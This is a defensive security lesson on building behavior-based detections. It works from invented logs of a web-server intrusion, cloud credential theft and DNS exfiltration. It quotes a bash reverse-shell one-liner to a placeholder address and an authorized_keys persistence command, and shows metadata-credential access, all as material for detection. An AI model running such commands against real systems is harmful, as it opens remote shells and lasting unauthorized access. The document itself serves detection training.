## Finding the Behavior the Attacker Cannot Skip

### Advance Organizer

**Where you are.** In *The Pyramid of Pain as a Trade-off*, you saw that matching things higher on the pyramid costs the attacker more to change, but costs you more data and noise. This unit answers the next question: **how do you find something high up that is worth matching?**

**What you already have.** In *Intrusion Shapes*, a flaw in a web application let attacker input run commands, and the server then connected out to the attacker (a reverse shell). In *Where Host Meets Cloud*, a process on a virtual machine could obtain that machine's cloud credentials.

**The problem.** After an incident you have exact strings: a command line, an address, a file hash. The attacker chose most of them freely and can choose differently next time.

> [!question] Entry Prediction  
> Your logs show a web server ran this:
>
> `bash -i >& /dev/tcp/203.0.113.44/4444 0>&1`
>
> A teammate writes a detection that matches this exact text. The web flaw is still open. What is the cheapest change that defeats the detection? What would the attacker find hard to change?

> [!check]- Answer & Why  
> **Cheapest change:** use port `443` instead of `4444`. A few keystrokes, and the text no longer matches.
>
> **Hard to change:** to control the server this way, the attacker must make the web service run something it would not normally run, and must get commands in and results out. The rest of this unit turns that intuition into a method, and shows where even this statement has limits.

---

### Concrete-to-Abstract Model

#### One intrusion, three log sources

All records here are invented and trimmed for reading. Times are UTC.

**1. Host audit records.** A web application running as user ID 33 starts a shell, which starts `bash`:

```text
type=SYSCALL msg=audit(1797561662.114:88121): syscall=59 success=yes ppid=4470 pid=4471
    auid=4294967295 uid=33 comm="bash" exe="/usr/bin/bash" key="exec"
type=EXECVE  msg=audit(1797561662.114:88121): argc=3 a0="bash" a1="-c"
    a2=62617368202D69203E26202F6465762F7463702F3230332E302E3131332E34342F3434343420303E2631
```

The hex field `a2` decodes to the line in the prediction. The `auid` value `4294967295` means "no login ID set", which is normal for a background service.

The same process then replaces itself with the interactive shell:

```text
type=EXECVE  msg=audit(1797561662.129:88122): argc=2 a0="bash" a1="-i"
```

Notice that the address is **absent** from this second record. The redirection (`>& /dev/tcp/...`) is an instruction to the shell, which opens the connection itself. It is not an argument passed to the new program.

**2. Egress flow record** (connection metadata only):

```json
{"ts":"2026-12-18T02:41:02.121Z","src":"10.0.4.17","dst":"203.0.113.44","dport":4444,
 "bytes_out":48210,"bytes_in":2961,"sni":null}
```

**3. Later, on the host and then in the cloud audit log:**

```text
02:49:12  host=web-01  pid=4502 (child of 4471)  exe=/usr/bin/curl  connect 169.254.169.254:80
```

```json
{"eventTime":"2026-12-18T02:52:40Z","eventName":"AssumeRole",
 "sourceIPAddress":"203.0.113.90",
 "userIdentity":{"type":"AssumedRole","accessKeyId":"ASIAEXAMPLEWEB",
   "arn":"arn:aws:sts::111122223333:assumed-role/web-app/i-0a1b2c3d4e5f67890"},
 "requestParameters":{"roleArn":"arn:aws:iam::111122223333:role/backup-reader",
   "roleSessionName":"sync"},
 "responseElements":{"credentials":{"accessKeyId":"ASIAEXAMPLEBACKUP"}}}
```

In words: a process under the reverse shell contacted the metadata service. Minutes later the web host's role credential was used from an outside address to assume a second role.

#### Separating required steps from incidental details

A **required step** is something that must happen for the attacker to reach the goal. An **incidental detail** is something that happened this time but could have been otherwise.

```mermaid
flowchart TD
    A["Attacker input reaches the web app"] --> B["Web service causes new code to run"]
    B --> C["Commands go in and results come out"]
    C --> D["Role credential is read on the host"]
    D --> E["Signed request reaches the cloud control plane"]
    B -.- B1["Incidental: shell name, script language, file name"]
    C -.- C1["Incidental: IP address, port, how bytes are relayed"]
    D -.- D1["Incidental: curl or another client"]
    E -.- E1["Incidental: API action chosen, session name"]
```

The solid path is what the attacker is trying to do. The dotted notes are choices about how to do it.

#### Three ideas

**Behavioral invariant:** an observable step that every method must take to reach a *stated goal* within a *stated range of methods*. The two qualifiers matter. Nothing is invariant for all attacks.

**Required-step analysis:** the procedure for finding one.

1. State the attacker's goal.
2. List the details you observed.
3. For each detail, ask the **swap question**: *could the attacker still reach the goal if this were changed or removed?* If yes, it is incidental.
4. For what survives, check that one of your sensors records it.
5. Ask who else does it legitimately.
6. Write down the routes that avoid it.

**Level of generalization:** how broadly you state the behavior. A narrow statement names one command. A broad one names an effect that many commands produce.

#### The same attack at five levels

Imagine the attacker returns and tries other routes:

- **Python relay:** a Python program holds the connection and passes bytes to a shell through a *pseudo-terminal* (a software imitation of a keyboard and screen).
- **Pipe relay:** `nc`, a small tool that carries bytes over a network, is linked to a shell through *pipes* (channels from one program to another).
- **Own binary:** the web app directly launches the attacker's compiled program, with no shell.
- **Web shell:** a planted script runs one command per incoming web request and returns the result in the response.
- **In-app code:** attacker code runs inside the already running web application, so no new program starts.

| Level: what is matched | New address | Python relay | Pipe relay | Own binary | Web shell | In-app code | Benign matches, 30 days |
| --- | --- | --- | --- | --- | --- | --- | --- |
| **A.** Exact observed command line | ✗ | ✗ | ✗ | ✗ | ✗ | ✗ | 0 |
| **B.** Arguments contain `/dev/tcp/` | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ | 1 |
| **C.** Under the web service, a shell reads input straight from a network socket | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ | 0 |
| **D.** One process tree under the web service has a shell **and** an outbound connection | ✓ | ✓ | ✓ | ✗ | ✗ | ✗ | 4 |
| **E.** Web service starts any program outside the short list its job needs | ✓ | ✓ | ✓ | ✓ | ✓ | ✗ | 58 |

The benign counts are invented for illustration. Level B's one benign match could be a health check that uses `/dev/tcp/` to test a database port.

Level C sounds technical and precise, yet both relays slip past it because their shell reads from a pipe or pseudo-terminal. It also needs a sensor that records what a program's input is connected to, which the audit records above do not.

**Now count.** Suppose those 30 days hold exactly one real attack, the original one. Each level catches it.

- Level A precision: $1/(1+0) = 100\%$
- Level D precision: $1/(1+4) = 20\%$
- Level E precision: $1/(1+58) \approx 1.7\%$

Judged only on the incident you already had, level A looks best. **Past data containing one method cannot tell you how a detection handles other methods.** You need the swap question for that. Judged only on coverage, level E looks best, but 58 of its 59 alerts are benign, and people learn to dismiss alerts like that.

A reasonable choice is the broadest level whose benign matches you can explain and handle. Here that may be D for urgent alerts, with E added if the service rarely starts programs.

#### What level D looks like on a stream of records

This reads events as they arrive. It assumes each event is one JSON line with a stable process key (PID plus start time) for the process and its parent.

```python
import json, sys

SHELLS = {"/usr/bin/sh", "/usr/bin/dash", "/usr/bin/bash"}
web = load_web_service_keys()     # keys of the web server's own processes (not shown)
tree = {}                         # lookup index: process key -> first process of its tree
shell, net, done = set(), set(), set()

for line in sys.stdin:                        # handle one event at a time
    e = json.loads(line)
    me, parent = e["proc"], e["parent"]
    if parent in tree:                        # descendants join their parent's tree
        tree[me] = tree[parent]
    elif parent in web and e["action"] == "exec":
        tree[me] = me                         # the web service launched a program
    if me not in tree:
        continue                              # unrelated to the web service
    root = tree[me]
    if e["action"] == "exec" and e["exe"] in SHELLS:
        shell.add(root)                       # this tree has run a shell
    if e["action"] == "connect":
        net.add(root)                         # this tree has connected out
    if root in shell and root in net and root not in done:
        done.add(root)                        # alert once per tree
        print("ALERT", root, line)
```

The broader behavior costs more: the program must remember process trees. If a child's event arrives before its parent's, or the sensor drops one under load, this simple version can miss the tree.

---

### Worked → Faded Practice + Misconception Repair

#### Worked example: the stolen instance credential

**Step 1. Goal.** Use the web host's cloud permissions *from the attacker's own machine*.  
*Why so specific:* the goal decides which steps are required.

**Steps 2 and 3. Ask the swap question of each detail.**

| Observed detail | Verdict | Why |
| --- | --- | --- |
| `curl` contacted the metadata service | Client is incidental | Any HTTP client works |
| Credential was read from the metadata service | Required in this route, but weak alone | Legitimate software on the host does this too |
| `AssumeRole` into `backup-reader` | Incidental | The attacker could use `web-app` permissions directly |
| Session name `sync` | Incidental | The caller chooses it |
| Source `203.0.113.90` | The exact value is incidental | Another outside machine works |
| Source is **not the instance** | **Required** | Using it elsewhere means requests come from elsewhere (see the proxy route below) |

*Why this matters:* a step can be required and still be useless, because normal activity takes it constantly. Look for the step that is required for the attacker and unusual for everyone else.

**Invariant:** a request signed with an instance's role credential arrives from a source that does not belong to that instance.

**Step 4. Sensor.** The cloud audit log records the source address. The platform puts the instance ID at the end of the session ARN, so use that ID as the join key into a list of each instance's addresses. The list must reflect the addresses in use **at the time of the event**.

**Step 5. Count legitimate matches.** In 90 days of invented data, instance roles used 4,001 temporary keys. Twelve were used from unlisted addresses, and one of those was the attack.

- Precision: $1/12 \approx 8\%$
- False positive rate: $11/4000 \approx 0.28\%$

A small false positive rate still gives poor precision, because attacks are so rare.

Nine of the 11 benign keys came through a new *NAT gateway* (a shared device that rewrites private addresses into one public address) that was missing from the list. Adding it gives:

- Precision: $1/3 \approx 33\%$
- False positive rate: $2/4000 = 0.05\%$

*Why this worked:* the gain came from better joining information, not from collecting more events.

**Step 6. Routes that avoid it.** The attacker can run cloud commands on the compromised host, or relay requests through it. Both arrive from the instance's own address. Private addresses can also repeat across different cloud networks, so where a request used a private doorway to the service (a *VPC endpoint*), compare that doorway's ID as well.

**Follow the chain.** The new key `ASIAEXAMPLEBACKUP` belongs to a `backup-reader` session with no instance ID in its name. Use issued-key linkage to trace it back to `ASIAEXAMPLEWEB`.

#### Faded practice: data leaving through DNS

A host whose direct outbound connections are restricted produces these records:

```text
02:58:11 web-01 TXT mzxw6ytboi4dcmrsgq3tknzxha4tsmbr.t.updates-cdn.example NOERROR
02:58:11 web-01 TXT gezdgnbvgy3tqojqgezdgnbvgy3tqojr.t.updates-cdn.example NOERROR
... 1,900 unique names under t.updates-cdn.example within 10 minutes
```

**Steps 1 and 2 are done for you.** Goal: move data out using name lookups. Details: the parent domain, the query type `TXT`, an encoding that uses letters and digits, the rate, and the tool that produced them.

> [!question] Complete Steps 3 to 6  
> Which details are incidental? State the invariant, name a legitimate source of matches, and give one route that avoids it.

> [!check]- Answer & Why  
> **Incidental:** the parent domain (another can be registered), `TXT` (data rides in the *name*, so other query types can carry it out), the specific encoding, the rate, and the tool.
>
> **Invariant:** the data must be written into query names under a domain whose authoritative server the attacker can read. So one host sends many different names under one parent domain, carrying a large total of encoded characters.
>
> **Why total characters is strong:** an encoding with 5 bits per character needs at least $1{,}000{,}000 \times 8/5 = 1{,}600{,}000$ characters to carry 1,000,000 bytes. At about 200 usable characters per name, that is at least 8,000 queries. Slowing down spreads them out but does not remove them, so total over a long enough time span.
>
> **Legitimate matches:** some security products and content delivery networks also generate many unique names.
>
> **Routes that avoid it:** send the data over HTTPS to a trusted service, or split it across many parent domains so each stays small. The second costs the attacker more domains.

#### Misconception repair

> **"We match the exact command we saw during the incident, so this is behavioral detection."**

It feels right because the string *came from* observed behavior. But it records one attempt, including an address, a port, and spelling that the attacker chose.

The causal point: **when every part must match, changing any one part defeats the match, so the attacker changes the cheapest one.** Including a long, sophisticated-looking command does not help if it contains a port number that costs nothing to change. Behavioral detection describes an effect that survives such choices.

Three related traps:

- **"Block the hash and IP address, and we are covered."** A rebuilt file has a new hash and a new server has a new address. Blocklists are still useful for finding other machines touched by *this* intrusion, but they are not durable.
- **"More logs will fix it."** More flow records will not say which process opened a connection. A process-to-connection event, or a reliable join, will.
- **"It fired, so power off the host first."** That destroys live evidence such as running processes and open connections. It also does nothing to the credential copy the attacker already holds. Limiting the damage (*containment*) must consider both: for example, isolating the host's network while it keeps running, and denying the role sessions already issued.

---

### Exit Check (Production & Transfer)

> [!question] Explain the cause  
> Why can an exact-command detection score 100% precision on your incident data and still fail against the same attacker next week?

> [!check]- Answer & Why  
> Precision only describes the matches you got on the data you tested. The exact string matches the recorded attack and nothing benign, so the score is perfect. It says nothing about methods absent from that data. Because every character must match, the attacker needs to change only the cheapest incidental detail, such as the port.

> [!question] Apply it to something new  
> From a reverse shell, an attacker ran:
>
> `echo 'ssh-ed25519 AAAA...' >> /home/deploy/.ssh/authorized_keys`
>
> A teammate proposes: "alert when program arguments contain `>> /home/deploy/.ssh/authorized_keys`."
>
> 1. Why might this miss even the *identical* typed command?
> 2. State the invariant and how to observe it.
> 3. Name a legitimate match and one route to persistence that your behavior does not cover.

> [!check]- Answer & Why  
> **1.** In `bash`, `echo` is *built in*: the shell does the work itself and starts no new program. The `>>` redirection is also handled by the shell. Typed into an already running shell, this produces no `execve` record at all.
>
> **2.** Goal: keep SSH access to the `deploy` account. Invariant within this method: the content the SSH server accepts as that account's keys must change. For the standard key file, use a file-write watch:
>
> `-w /home/deploy/.ssh/authorized_keys -p wa -k ssh_keys`
>
> This records a process opening the file for writing or changing its attributes, whether it used `echo`, an editor, a copy, or a script.
>
> **3.** A configuration management tool adding approved keys will match, so check the writing program's path and the login ID against expected changes. Not covered: cron jobs, systemd units, another account's key file, or a change to SSH server settings that makes it read keys from somewhere else. "Keep access to this host" is a broader goal than "add a key to this file", and needs more than this one behavior.

---

### Retention Anchors

**Core primitives**

- **Behavioral invariant:** a step required for a stated goal within a stated range of methods.
- **Required-step analysis:** goal → details → swap question → sensor → legitimate matches → routes around.
- **Level of generalization:** how broadly the behavior is stated.

**Causal edges**

- All parts must match → one cheap change defeats the detection.
- Broader statement → more methods caught → usually more benign matches and more state to keep.
- Rare attacks → even a small false positive rate can give low precision.
- Better joining information → fewer false matches, with no extra event volume.

**Boundary conditions**

- A required step that normal software takes constantly is weak on its own.
- A behavior your sensors do not record cannot be detected.
- Changing the attacker's goal or range of methods can change the invariant.
- Always name the routes that avoid your behavior.
